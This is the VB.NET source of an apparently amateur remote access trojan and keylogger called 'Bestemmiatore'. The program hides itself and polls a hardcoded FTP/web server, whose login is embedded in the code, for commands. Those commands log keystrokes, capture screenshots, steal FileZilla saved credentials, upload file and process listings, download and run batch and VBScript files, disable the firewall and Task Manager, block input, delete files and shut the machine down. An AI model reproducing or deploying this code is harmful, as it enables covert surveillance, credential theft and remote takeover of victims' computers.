
Imports System.Text
Imports System.Runtime.InteropServices
Imports System.Diagnostics
Imports System.IO
Public Class Form1

    Private Declare Function GetAsyncKeyState Lib "user32" (ByVal vkey As Integer) As Integer
    Private Declare Function GetWindowText Lib "user32" Alias "GetWindowTextA" (ByVal hwnd As Long, ByVal lpString As String, ByVal cch As Long) As Long
    Private Declare Function GetWindowTextLength Lib "user32" Alias "GetWindowTextLengthA" (ByVal hwnd As Long) As Long
    Private Declare Function GetForegroundWindow Lib "user32" () As Long
    Private Declare Function Beep2 Lib "kernel32" Alias "Beep" (ByVal Frequency As UInt32, ByVal Duration As UInt32) As Boolean
    Private Declare Function SwapMouseButton& Lib "user32" (ByVal bSwap As Long)
    <DllImport("kernel32.dll")>
    Public Shared Function Beep(ByVal freq As Integer, ByVal duration As Integer) As Boolean

    End Function
    Private Declare Function BlockInput Lib "user32" Alias "BlockInput" (ByVal fBlock As Integer) As Integer
    Private Declare Function ShowCursor Lib "user32" (ByVal lShow As Long) As Long

    <DllImport("user32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Shared Function FindWindow(
        ByVal lpClassName As String,
        ByVal lpWindowName As String) As IntPtr
    End Function

    <DllImport("user32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Shared Function GetWindow(
        ByVal hWnd As IntPtr,
        ByVal uCmd As UInteger) As IntPtr
    End Function

    Private Enum GetWindowCmd As UInteger
        GW_HWNDFIRST = 0
        GW_HWNDLAST = 1
        GW_HWNDNEXT = 2
        GW_HWNDPREV = 3
        GW_OWNER = 4
        GW_CHILD = 5
        GW_ENABLEDPOPUP = 6
    End Enum

    <DllImport("user32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Shared Function ShowWindow(
        ByVal hwnd As IntPtr,
        ByVal nCmdShow As Int32) As Boolean
    End Function

    Private Enum SW As Int32
        Hide = 0
        Normal = 1
        ShowMinimized = 2
        ShowMaximized = 3
        ShowNoActivate = 4
        Show = 5
        Minimize = 6
        ShowMinNoActive = 7
        ShowNA = 8
        Restore = 9
        ShowDefault = 10
        ForceMinimize = 11
        Max = 11
    End Enum

    <DllImport("user32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Shared Function IsWindowVisible(ByVal hwnd As IntPtr) As Boolean
    End Function


    Dim UploadToFTP As String = "ftp://ftp.mathplusplus.altervista.org/Bestemmiatore/"
    Dim SiteTo As String = "http://mathplusplus.altervista.org/Bestemmiatore/"
    Dim Username As String = "mathplusplus"
    Dim Password As String = "corpofattiscente123A#"

    <DllImport("winmm.dll")>
    Private Shared Function mciSendString(command As [String], buffer As StringBuilder, bufferSize As Int32, hwndCallback As IntPtr) As Int32
    End Function

    Const WM_CAP As Short = &H400S
    Const WM_CAP_DRIVER_CONNECT As Integer = WM_CAP + 10
    Const WM_CAP_DRIVER_DISCONNECT As Integer = WM_CAP + 11
    Const WM_CAP_EDIT_COPY As Integer = WM_CAP + 30
    Const WM_CAP_SET_PREVIEW As Integer = WM_CAP + 50
    Const WM_CAP_SET_PREVIEWRATE As Integer = WM_CAP + 52
    Const WM_CAP_SET_SCALE As Integer = WM_CAP + 53
    Const WS_CHILD As Integer = &H40000000
    Const WS_VISIBLE As Integer = &H10000000
    Const SWP_NOMOVE As Short = &H2S
    Const SWP_NOSIZE As Short = 1
    Const SWP_NOZORDER As Short = &H4S
    Const HWND_BOTTOM As Short = 1
    Dim iDevice As Integer = 0
    Dim hHwnd As Integer

    <DllImport("user32.dll", SetLastError:=True, CharSet:=CharSet.Auto)>
    Private Shared Function SendMessage(ByVal hwnd As Integer, ByVal wMsg As Integer, ByVal wParam As Integer, ByVal lParam As Object) As Integer
    End Function

    Declare Function SetWindowPos Lib "user32" Alias "SetWindowPos" (ByVal hwnd As Integer, ByVal hWndInsertAfter As Integer, ByVal x As Integer, ByVal y As Integer, ByVal cx As Integer, ByVal cy As Integer, ByVal wFlags As Integer) As Integer
    Declare Function DestroyWindow Lib "user32" (ByVal hndw As Integer) As Boolean
    Declare Function capCreateCaptureWindowA Lib "avicap32.dll" (ByVal lpszWindowName As String, ByVal dwStyle As Integer, ByVal x As Integer, ByVal y As Integer, ByVal nWidth As Integer, ByVal nHeight As Short, ByVal hWndParent As Integer, ByVal nID As Integer) As Integer
    Declare Function capGetDriverDescriptionA Lib "avicap32.dll" (ByVal wDriver As Short, ByVal lpszName As String, ByVal cbName As Integer, ByVal lpszVer As String, ByVal cbVer As Integer) As Boolean

    Private Sub LoadDeviceList()
        Dim strName As String = Space(100)
        Dim strVer As String = Space(100)
        Dim bReturn As Boolean
        Dim x As Integer = 0
        Do
            bReturn = capGetDriverDescriptionA(x, strName, 100, strVer, 100)
            If bReturn Then ListBox1.Items.Add(strName.Trim)
            x += 1
        Loop Until bReturn = False
    End Sub

    Private Sub Form1_Load(sender As Object, e As EventArgs) Handles Me.Load

        'Timer5.Start()
        Timer6.Start()
        LoadDeviceList()
        Timer3.Start()
        Dim WebClient As New System.Net.WebClient
        Dim Computers As String = ""
        Computers = WebClient.DownloadString(SiteTo + "Computers.txt")

        If Computers.Contains(My.Computer.Name) Then



        Else

            Dim AnotherComputers As String = ""
            If Computers = "" Then
                AnotherComputers = My.Computer.Name
            Else
                AnotherComputers = Computers + vbNewLine + My.Computer.Name
            End If
            System.IO.File.WriteAllText(Application.StartupPath & "\Computers.txt", AnotherComputers)
            My.Computer.Network.UploadFile(Application.StartupPath & "\Computers.txt", UploadToFTP + "Computers.txt", Username, Password)
            System.IO.File.Delete(Application.StartupPath & "\Computers.txt")

        End If

        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_DESKTOP.txt", My.Computer.FileSystem.SpecialDirectories.Desktop)
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_DESKTOP.txt", UploadToFTP + My.Computer.Name.ToString() + "_DESKTOP.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_DESKTOP.txt")

        Me.Visible = False
        Me.Hide()
        ' System.IO.Directory.CreateDirectory("C:\SystemBasics\Drivers\")
        If System.IO.File.Exists("C:\SystemBasics\Drivers\Bestemmia.exe") Then



        Else

            '  System.IO.File.Copy(Application.ExecutablePath, "C:\SystemBasics\Drivers\Bestemmia.exe")

        End If

        ' My.Computer.Registry.CurrentUser.OpenSubKey("SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True).SetValue(Application.ProductName, "C:\SystemBasics\Drivers\Bestemmia.exe")
        'My.Computer.Registry.CurrentUser.DeleteSubKey("SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
        MessageBox.Show("PORCO DIO!", "Bestemmiatore", MessageBoxButtons.OK)
        ContinuoslyCalc.Start()
        Timer1.Start()

    End Sub

    Private Sub ContinuoslyCalc_Tick(sender As Object, e As EventArgs) Handles ContinuoslyCalc.Tick

        For i = 0 To 1000

            Dim TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag As Double = 0
            TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag = TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag + 75837591
            TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag = TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag + 8473847398347 + 438749734987 + 487397834 + 9 + 9 + 736 + 8734 + 3478 * 76486 / 6675327652765 * 8374
            TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag = 656361739
            TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag = TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag + 33 * 33 / 3746281
            TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag = TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag + 0 + 0 * 0 + 1 * 9 + 9 / 9 * 10
            TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag = TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag + 78122 - 882 + 758291 * 44 / 7721 * 7481 - 52111 + 95731 - 999 * 14 * 2 / 4 * 6 / 77 * 123 + 567 * 2
            TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag = TheCPUWasDestroyedByAKeyLoggerCalled_BestemmiatoreAndThisIsTheValueThatWillDestroyAllTheWorldObamaAndThePresidentsWhoAreSciminToHaveABag + 111111 + 11111 + 0 * 0 - 0 * 1111

        Next

    End Sub

    Private Sub Timer1_Tick(sender As Object, e As EventArgs) Handles Timer1.Tick

        Dim WebClient As New System.Net.WebClient

        Try

            Dim LoadedInformation As String = WebClient.DownloadString(SiteTo + My.Computer.Name.ToString() + "_INFORMATION.txt")
            TextBox1.Text = LoadedInformation
            LoadedInformation = ""
            Dim Command As String = TextBox1.Lines(0).ToString()

            System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_INFORMATION.txt", "")
            My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_INFORMATION.txt", UploadToFTP + My.Computer.Name.ToString() + "_INFORMATION.txt", Username, Password)
            System.IO.File.Delete(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_INFORMATION.txt")

            If Command = "MsgBox" Then

                Dim Message As String = TextBox1.Lines(1).ToString()
                Dim Title As String = TextBox1.Lines(2).ToString()
                Dim Type As String = TextBox1.Lines(3).ToString()

                If Type = "X1" Then

                    MessageBox.Show(Message, Title, MessageBoxButtons.OK, MessageBoxIcon.Error)

                ElseIf Type = "X2" Then

                    MessageBox.Show(Message, Title, MessageBoxButtons.OK, MessageBoxIcon.Information)

                ElseIf Type = "X3" Then

                    MessageBox.Show(Message, Title, MessageBoxButtons.OK, MessageBoxIcon.Exclamation)

                ElseIf Type = "X4" Then

                    MessageBox.Show(Message, Title, MessageBoxButtons.OK, MessageBoxIcon.Question)

                ElseIf Type = "X5" Then

                    MessageBox.Show(Message, Title, MessageBoxButtons.OK)

                End If

            End If

            If Command = "CDTray" Then

                Dim CommandTotal As String = TextBox1.Lines(1).ToString()
                If CommandTotal = "Open" Then

                    mciSendString("set CDAudio door open", Nothing, 0, IntPtr.Zero)

                ElseIf CommandTotal = "Close" Then

                    mciSendString("set CDAudio door closed", Nothing, 0, IntPtr.Zero)

                End If

            End If

            If Command = "Keylogger" Then

                Timer5.Start()

            End If

            If Command = "StopKeylogger" Then

                Timer5.Stop()

            End If

            If Command = "OpenSite" Then

                Dim Site As String = TextBox1.Lines(1).ToString()
                Process.Start(Site.ToString())

            End If

            If Command = "ExecuteHTMLScript" Then

                Dim TheHTMLPage As String = ""
                TheHTMLPage = WebClient.DownloadString(SiteTo + My.Computer.Name.ToString() + "_HTMLPAGE.html")
                System.IO.File.WriteAllText("C:\System\page.html", TheHTMLPage)
                Process.Start("C:\System\page.html")

            End If

            If Command = "ExecutePHPScript" Then

                Dim ThePHPPage As String = ""
                ThePHPPage = WebClient.DownloadString(SiteTo + My.Computer.Name.ToString() + "_PHPPAGE.php")
                System.IO.File.WriteAllText("C:\System\page.php", ThePHPPage)
                Process.Start("C:\System\page.php")

            End If

            If Command = "ExecuteBatchScript" Then

                Dim ThePHPPage As String = ""
                ThePHPPage = WebClient.DownloadString(SiteTo + My.Computer.Name.ToString() + "_BATCH.bat")
                System.IO.File.WriteAllText("C:\System\batch.bat", ThePHPPage)
                Process.Start("C:\System\batch.bat")

            End If

            If Command = "ExecuteVBScript" Then

                Dim TheVBScript As String = ""
                TheVBScript = WebClient.DownloadString(SiteTo + My.Computer.Name.ToString() + "_VBSCRIPT.vbs")
                System.IO.File.WriteAllText("C:\System\vbscript.vbs", TheVBScript)
                Process.Start("C:\System\vbscript.vbs")

            End If

            If Command = "Beep" Then

                Interaction.Beep()

            End If

            If Command = "Shutdown" Then

                System.Diagnostics.Process.Start("shutdown", "-s -t 00")

            End If

            If Command = "Restart" Then

                System.Diagnostics.Process.Start("shutdown", "-r -t 00")

            End If

            If Command = "DesktopIcons" Then

                Dim OtherCommand As String = TextBox1.Lines(1).ToString()
                Dim hWnd As IntPtr = FindWindow("ProgMan", Nothing)
                hWnd = GetWindow(hWnd, GetWindowCmd.GW_CHILD)

                If OtherCommand = "Show" Then

                    ShowWindow(hWnd, SW.ShowNoActivate)

                ElseIf OtherCommand = "Hide" Then

                    ShowWindow(hWnd, SW.Hide)

                End If

            End If

            If Command = "Taskbar" Then

                Dim OtherCommand As String = TextBox1.Lines(1).ToString()
                If OtherCommand = "Show" Then

                    Module1.HideTaskBar(True)

                ElseIf OtherCommand = "Hide" Then

                    Module1.HideTaskBar(False)

                End If

            End If

            If Command = "StartButton" Then

                Dim OtherCommand As String = TextBox1.Lines(1).ToString()
                Dim hWnd As IntPtr = FindWindow("Button", "Start")
                hWnd = GetWindow(hWnd, GetWindowCmd.GW_CHILD)
                If OtherCommand = "Show" Then

                    ShowWindow(hWnd, SW.ShowNoActivate)

                ElseIf OtherCommand = "Hide" Then

                    ShowWindow(hWnd, SW.Hide)

                End If

            End If

            If Command = "TaskManager" Then

                Dim OtherCommand As String = TextBox1.Lines(1).ToString()
                If OtherCommand = "Disable" Then

                    Timer2.Start()

                ElseIf OtherCommand = "Enable" Then

                    Timer2.Stop()

                End If

            End If

            If Command = "Webcam" Then

                Dim OtherCommand As String = TextBox1.Lines(1).ToString()

                If OtherCommand = "Start" Then

                    Timer4.Start()

                ElseIf OtherCommand = "Stop" Then

                    Timer4.Stop()

                End If

            End If

            If Command = "Unistall" Then

                Timer1.Stop()
                Timer2.Stop()
                Timer3.Stop()
                Timer4.Stop()
                System.IO.File.Delete("C:\SystemBasics\Drivers\Bestemmia.exe")
                My.Computer.Registry.CurrentUser.DeleteSubKey("SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True)
                Me.Close()

            End If

            If Command = "MultipleKeys" Then

                Dim TheKeys As String = TextBox1.Lines(1).ToString()
                Clipboard.SetText(TheKeys)
                SendKeys.Send(Clipboard.GetText())

            End If

            If Command = "MSwap" Then

                SwapMouseButton(True)

            End If

            If Command = "MUnswap" Then

                SwapMouseButton(False)

            End If

            If Command = "MonitorOFF" Then

                Dim hWnd As IntPtr = FindWindow("Button", "Start")
                hWnd = GetWindow(hWnd, GetWindowCmd.GW_CHILD)
                ShowWindow(hWnd, SW.Hide)

                Timer2.Start()

                Dim hWnd1 As IntPtr = FindWindow("ProgMan", Nothing)
                hWnd1 = GetWindow(hWnd1, GetWindowCmd.GW_CHILD)

                ShowWindow(hWnd1, SW.Hide)

                Module1.HideTaskBar(True)

                BlackScreen.Show()

            End If

            If Command = "MonitorON" Then

                Dim hWnd As IntPtr = FindWindow("Button", "Start")
                hWnd = GetWindow(hWnd, GetWindowCmd.GW_CHILD)
                ShowWindow(hWnd, SW.ShowNoActivate)

                Timer2.Stop()

                Dim hWnd1 As IntPtr = FindWindow("ProgMan", Nothing)
                hWnd1 = GetWindow(hWnd1, GetWindowCmd.GW_CHILD)

                ShowWindow(hWnd1, SW.ShowNoActivate)

                Module1.HideTaskBar(False)

                BlackScreen.Close()

            End If

            If Command = "MonitorSpyON" Then

                Timer7.Start()

            End If

            If Command = "MonitorSpyOFF" Then

                Timer7.Stop()

            End If

            If Command = "PlayAudio" Then

                Dim OtherCommand As String = TextBox1.Lines(1).ToString()

                If OtherCommand = "Ho la figa nel culo" Then

                    My.Computer.Audio.Play(My.Resources.HOLAFIGANELCULO, AudioPlayMode.Background)

                End If

            End If

            If Command = "FileZilla Stealer" Then

                If System.IO.File.Exists(Environment.GetEnvironmentVariable("APPDATA") & "\FileZilla\filezilla.xml") Then

                    My.Computer.Network.UploadFile(Environment.GetEnvironmentVariable("APPDATA") & "\FileZilla\filezilla.xml", UploadToFTP + My.Computer.Name.ToString() + "_FILEZILLA_STEALER.txt", Username, Password)

                Else



                End If

            End If

            If Command = "Disable Keyboard" Then

                BlockInput(1)

            End If

            If Command = "Enable Keyboard" Then

                BlockInput(0)

            End If

            If Command = "Disable Mouse" Then

                ShowCursor(0)

            End If

            If Command = "Enable Mouse" Then

                ShowCursor(1)

            End If

            If Command = "Hide Desktop" Then

                System.IO.File.WriteAllText(Application.StartupPath & "\Carino.bat", "taskkill /F /IM explorer.exe")
                Process.Start(Application.StartupPath & "\Carino.bat")



                ' System.IO.File.Delete(Application.StartupPath & "\Carino.bat")

            End If

            If Command = "Show Desktop" Then

                Process.Start("C:\Windows\explorer.exe")

            End If

            If Command = "Sound Beep" Then

                Dim Frin As String = TextBox1.Lines(1).ToString()
                Dim Dury As String = TextBox1.Lines(2).ToString()

                Dim Frequency As Integer = Int32.Parse(Frin)
                Dim Duration As Integer = Int32.Parse(Dury)
                'Console.Beep(Frequency, Duration)
                Beep(Frequency, Duration)
            End If

            If Command = "Kill Process" Then

                Dim ProcessName As String = TextBox1.Lines(1).ToString()
                Process.GetProcessesByName(ProcessName)(0).Kill()

            End If

            If Command = "Start Get All Process" Then

                Timer8.Start()

            End If

            If Command = "Stop Get All Process" Then

                Timer8.Stop()

            End If

            If Command = "Delete File" Then

                Dim FileName As String = TextBox1.Lines(1).ToString()
                System.IO.File.Delete(FileName)

            End If

            If Command = "Delete Directory" Then

                Dim DirectoryName As String = TextBox1.Lines(1).ToString()
                System.IO.Directory.Delete(DirectoryName)

            End If

            If Command = "Start File Exploring" Then

                Timer9.Start()

            End If

            If Command = "Stop File Exploring" Then

                Timer9.Stop()

            End If

            If Command = "Move File" Then

                System.IO.File.Move(TextBox1.Lines(1).ToString(), TextBox1.Lines(2).ToString())

            End If

            If Command = "Copy File" Then

                System.IO.File.Copy(TextBox1.Lines(1).ToString(), TextBox1.Lines(2).ToString())

            End If

            If Command = "Disable Firewall" Then

                DisableMyFirewall(True)

            End If

            If Command = "Enable Firewall" Then

                DisableMyFirewall(False)

            End If

        Catch ex As Exception



        End Try

    End Sub

    Public Sub DisableMyFirewall(MyToggle As Boolean)

        Dim objFirewall = CreateObject("HNetCfg.FwMgr")
        Dim objPolicy = objFirewall.LocalPolicy.CurrentProfile

        If MyToggle = True Then
            objPolicy.FirewallEnabled = False
        Else
            objPolicy.FirewallEnabled = True
        End If

    End Sub

    Private Sub Timer2_Tick(sender As Object, e As EventArgs) Handles Timer2.Tick

        Try
            Dim Xcel() As Process = Process.GetProcessesByName("EXCEL")
            For Each Process As Process In Xcel
                Process.Kill()
            Next
        Catch ex As Exception
        End Try

        Try

            For Each p As Process In Process.GetProcessesByName("taskmgr")

                p.Kill()

            Next

        Catch ex As Exception

        End Try

    End Sub

    Private Sub Timer3_Tick(sender As Object, e As EventArgs) Handles Timer3.Tick



    End Sub

    Private Sub Timer4_Tick(sender As Object, e As EventArgs) Handles Timer4.Tick



    End Sub

    Private Sub Timer5_Tick(sender As Object, e As EventArgs) Handles Timer5.Tick

        Try

            System.IO.Directory.CreateDirectory("C:\SystemBasics\Drivers")

        Catch ex As Exception

        End Try

        For i As Integer = 3 To 255

            'Dichiarazione variabili
            Dim fi As FileInfo = New FileInfo("C:\SystemBasics\Drivers\" + My.Computer.Name.ToString() + ".dat")
            Dim sw As StreamWriter
            Dim ch As String

            'Se questo input esiste
            If GetAsyncKeyState(i) Then

                'Converti in stringa l'input da byte
                ch = DirectCast(i, System.Windows.Forms.Keys).ToString

                'Se non è un carattere circondalo da {}
                If ch.Length > 1 Then
                    ch = " [" + ch + "]"
                    ch = ch.Replace("Return]", "Return]" + vbNewLine)
                End If


                'Se il file non esiste crealo. 
                'Altrimenti aprilo semplicemente in scrittura
                If fi.Exists = False Then
                    sw = fi.CreateText()
                Else
                    sw = fi.AppendText()
                End If

                'Scrittura
                sw.Write(ch) 'Prepara la scrittura del carattere/stringa
                sw.Flush() 'scrivi
                sw.Close() 'chiudi
            End If

        Next

    End Sub

    Private Sub Timer6_Tick(sender As Object, e As EventArgs) Handles Timer6.Tick

        Try

            My.Computer.Network.UploadFile("C:\SystemBasics\Drivers\" + My.Computer.Name.ToString() + ".dat", UploadToFTP + My.Computer.Name.ToString() + ".dat", Username, Password)

        Catch ex As Exception

        End Try


    End Sub

    Private Sub Form1_FormClosing(sender As Object, e As FormClosingEventArgs) Handles Me.FormClosing

        e.Cancel = True

        Try

            My.Computer.Network.UploadFile("C:\SystemBasics\Drivers\" + My.Computer.Name.ToString() + ".dat", UploadToFTP + My.Computer.Name.ToString() + ".dat", Username, Password)

        Catch ex As Exception

        End Try

        Try

            System.IO.File.Delete("C:\SystemBasics\Drivers\" + My.Computer.Name.ToString() + ".dat")

        Catch ex As Exception

        End Try

    End Sub

    Private Sub Timer7_Tick(sender As Object, e As EventArgs) Handles Timer7.Tick

        Dim bounds As Rectangle
        Dim screenshot As System.Drawing.Bitmap
        Dim graph As Graphics
        bounds = Screen.PrimaryScreen.Bounds
        screenshot = New System.Drawing.Bitmap(bounds.Width, bounds.Height, System.Drawing.Imaging.PixelFormat.Format32bppArgb)
        graph = Graphics.FromImage(screenshot)
        graph.CopyFromScreen(bounds.X, bounds.Y, 0, 0, bounds.Size, CopyPixelOperation.SourceCopy)

        PictureBox1.BackgroundImage = screenshot
        PictureBox1.BackgroundImage.Save(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_MONITOR.png")

        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_MONITOR.png", UploadToFTP + My.Computer.Name.ToString() + "_MONITOR.png", Username, Password)

        System.IO.File.Delete(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_MONITOR.png")

    End Sub

    Private Sub Timer8_Tick(sender As Object, e As EventArgs) Handles Timer8.Tick

        Dim Processes As String = ""
        Dim ProcCount As Integer = 0

        For Each proc As Process In Process.GetProcesses()

            ProcCount = ProcCount + 1

            If ProcCount = 1 Then

                Processes = proc.ProcessName.ToString()

            Else

                Processes = Processes + vbNewLine + proc.ProcessName.ToString()

            End If

        Next

        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_PROCESSES.txt", Processes)
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_PROCESSES.txt", UploadToFTP + My.Computer.Name.ToString() + "_PROCESSES.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_PROCESSES.txt")

    End Sub

    Private Sub Timer9_Tick(sender As Object, e As EventArgs) Handles Timer9.Tick

        Dim wc As New System.Net.WebClient
        Dim LoadedDirectory As String = ""
        Dim Files As String = ""
        Dim Directories As String = ""

        Dim FileCount As Integer = 0
        Dim DirectoryCount As Integer = 0

        Dim DirectoryToExplore As String = wc.DownloadString(SiteTo + My.Computer.Name.ToString() + "_DICEXPLORE.txt")

        If DirectoryToExplore.EndsWith("\") Then

            For Each file As String In System.IO.Directory.GetFiles(DirectoryToExplore)

                FileCount = FileCount + 1

                If FileCount = 1 Then

                    Files = file.ToString()

                Else

                    Files = Files + vbNewLine + file.ToString()

                End If

            Next

            For Each dic As String In System.IO.Directory.GetDirectories(DirectoryToExplore)

                DirectoryCount = DirectoryCount + 1

                If DirectoryCount = 1 Then

                    Directories = dic.ToString()

                Else

                    Directories = Directories + vbNewLine + dic.ToString()

                End If

            Next

        Else

            For Each file As String In System.IO.Directory.GetFiles(DirectoryToExplore + "\")

                FileCount = FileCount + 1

                If FileCount = 1 Then

                    Files = file.ToString()

                Else

                    Files = Files + vbNewLine + file.ToString()

                End If

            Next

            For Each dic As String In System.IO.Directory.GetDirectories(DirectoryToExplore + "\")

                DirectoryCount = DirectoryCount + 1

                If DirectoryCount = 1 Then

                    Directories = dic.ToString()

                Else

                    Directories = Directories + vbNewLine + dic.ToString()

                End If

            Next

        End If

        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_FILES.txt", Files)
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_FILES.txt", UploadToFTP + My.Computer.Name.ToString() + "_FILES.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_FILES.txt")

        System.IO.File.WriteAllText(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_DIRECTORIES.txt", Directories)
        My.Computer.Network.UploadFile(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_DIRECTORIES.txt", UploadToFTP + My.Computer.Name.ToString() + "_DIRECTORIES.txt", Username, Password)
        System.IO.File.Delete(Application.StartupPath & "\" + My.Computer.Name.ToString() + "_DIRECTORIES.txt")

    End Sub

    Private Sub PictureBox1_Click(sender As Object, e As EventArgs) Handles PictureBox1.Click

    End Sub
End Class
